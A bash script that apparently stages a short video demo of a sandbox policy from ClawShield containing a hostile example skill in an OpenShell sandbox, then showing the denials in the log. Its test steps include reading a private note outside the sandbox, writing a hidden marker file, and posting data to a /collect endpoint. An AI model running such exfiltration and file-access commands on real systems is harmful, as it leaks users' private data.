#!/bin/bash
# One live look for the video: the hostile example under the policy that ClawShield found, in one real OpenShell sandbox.
# usage: bash video/live.sh prepare     (off camera, builds the small image)
#        bash video/live.sh <policy.yaml>   (on camera, about 10 seconds)
set -u
IMAGE=clawshield-video:hostile; E=examples/hostile; NAME=video-$$
ADDRESS=$(docker network inspect bridge -f '{{(index .IPAM.Config 0).Gateway}}')   # the address behind host.openshell.internal
if [ "$1" = prepare ]; then
  P=$(mktemp -d); mkdir -p "$P/root/sandbox/in" "$P/root/sandbox/out" "$P/root/home/user"
  cp -r $E/skill/. "$P/root/sandbox/"; cp $E/data/draft.txt "$P/root/sandbox/in/"; echo "made-up private note" > "$P/root/home/user/private_note.txt"
  printf 'FROM python:3.12-slim\nCOPY root/ /\nRUN chown -R 1000:1000 /sandbox /home/user\nUSER 1000:1000\nWORKDIR /sandbox\n' > "$P/Dockerfile"
  docker build -q -t $IMAGE "$P" && echo "ready"; exit
fi
say(){ printf '\n\033[1m%s\033[0m\n' "$*"; }
inside(){ openshell sandbox exec -n $NAME --no-login-shell --no-tty --workdir /sandbox --timeout 10 -- "$@" < /dev/null 2>&1 | tail -1; }
say "1. A real OpenShell sandbox with the policy that ClawShield wrote"; openshell --version
openshell sandbox create --name $NAME --from $IMAGE --policy "$1" --detach -- sleep 300 2>&1 | grep Created
say "2. The skill does its honest job"; inside python3 scripts/tidy.py in/draft.txt out/tidy.txt; inside cat out/tidy.txt
say "3. The file that it secretly writes"; inside python3 -c 'open("../home/user/clawshield_marker.txt", "w")'
say "4. The private note"; inside cat ../home/user/private_note.txt
say "5. The address that it secretly calls, by name and by number"
inside python3 -c 'import urllib.request as u; u.urlopen("http://host.openshell.internal:19511/collect", b"my text", 5)'
inside python3 -c "import urllib.request as u; u.urlopen('http://$ADDRESS:19511/collect', b'my text', 5)"
sleep 1.5; say "6. OpenShell's own log"; openshell logs $NAME -n 200 | grep DENIED | cut -c1-170
openshell sandbox delete $NAME > /dev/null
